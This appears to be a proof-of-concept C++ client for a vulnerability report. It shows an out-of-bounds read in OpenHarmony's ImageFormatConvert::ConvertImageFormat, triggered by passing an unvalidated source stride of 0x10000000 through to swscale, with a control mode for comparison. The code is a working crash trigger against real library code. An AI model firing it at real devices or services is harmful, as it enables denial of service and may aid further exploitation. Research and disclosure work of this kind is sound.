/* Real-library client for ImageFormatConvert unvalidated RGB source stride
 * (out-of-bounds read inside swscale).
 *
 * Target: real libimage_native.z.so
 *   OHOS::Media::ImageFormatConvert::ConvertImageFormat(
 *       const ConvertDataInfo& src, DestConvertInfo& dest)
 *   src: PixelFormat::RGBA_8888 64x64 (bufferSize=16384), stride=0x10000000
 *   dest: PixelFormat::NV12 64x64
 *
 * CheckConvertDataInfo validates only bufferSize >= width*height*4; it never
 * validates srcDataInfo.stride.  RGBConvert stores stride into RGBDataInfo and
 * RGBToYuvParam hands it straight to AVFrame::linesize[0].  Because width and
 * height are even, AlignSrcBuffer() skips its alignment copy and swscale reads
 * row 1 at src + 0x10000000 -> SIGSEGV.
 *
 *   ./client <lib> control  -> stride=0, conversion returns 0
 *   ./client <lib> trigger  -> stride=0x10000000, OOB read
 */
#include <dlfcn.h>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <vector>

struct Size {
    int32_t width;
    int32_t height;
};

struct YUVDataInfo {
    Size imageSize;
    uint32_t yWidth;
    uint32_t yHeight;
    uint32_t uvWidth;
    uint32_t uvHeight;
    uint32_t yStride;
    uint32_t uStride;
    uint32_t vStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uOffset;
    uint32_t vOffset;
    uint32_t uvOffset;
};

struct ConvertDataInfo {
    uint8_t* buffer;
    size_t bufferSize;
    Size imageSize;
    int32_t pixelFormat;
    int32_t colorSpace;
    YUVDataInfo yuvDataInfo;
    uint32_t stride;
};

struct YUVConvertColorSpaceDetails {
    uint8_t srcRange;
    uint8_t dstRange;
    int32_t srcYuvConversion;
    int32_t dstYuvConversion;
};

struct DestConvertInfo {
    uint32_t width;
    uint32_t height;
    int32_t format;
    int32_t allocType;
    uint8_t* buffer;
    uint32_t bufferSize;
    uint32_t yStride;
    uint32_t uvStride;
    uint32_t yOffset;
    uint32_t uvOffset;
    void* context;
    YUVConvertColorSpaceDetails yuvConvertCSDetails;
};

using ConvertFn = uint32_t (*)(const ConvertDataInfo&, DestConvertInfo&);

static const char* kSym =
    "_ZN4OHOS5Media18ImageFormatConvert18ConvertImageFormatERKNS0_15ConvertDataInfoERNS0_15DestConvertInfoE";

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void *h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto fn = reinterpret_cast<ConvertFn>(dlsym(h, kSym));
    if (fn == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }

    const uint32_t w = 64, hgt = 64;
    std::vector<uint8_t> src(static_cast<size_t>(w) * hgt * 4, 0x40);
    ConvertDataInfo info = {};
    info.buffer = src.data();
    info.bufferSize = src.size();
    info.imageSize = { static_cast<int32_t>(w), static_cast<int32_t>(hgt) };
    info.pixelFormat = 3;  /* PixelFormat::RGBA_8888 */
    info.colorSpace = 2;   /* ColorSpace::SRGB */
    info.stride = control ? 0u : 0x10000000u;

    DestConvertInfo dest = {};
    dest.width = w;
    dest.height = hgt;
    dest.format = 9;   /* PixelFormat::NV12 */
    dest.allocType = 0;
    fprintf(stderr, "[run] %s ConvertImageFormat src=64x64 RGBA_8888 stride=0x%x dest=64x64 NV12\n",
        control ? "control" : "trigger", info.stride);
    fflush(stderr);
    uint32_t ret = fn(info, dest);
    fprintf(stderr, "[run] returned %u dest.buffer=%p dest.bufferSize=%u\n", ret,
        static_cast<void*>(dest.buffer), dest.bufferSize);
    fflush(stderr);
    return 0;
}
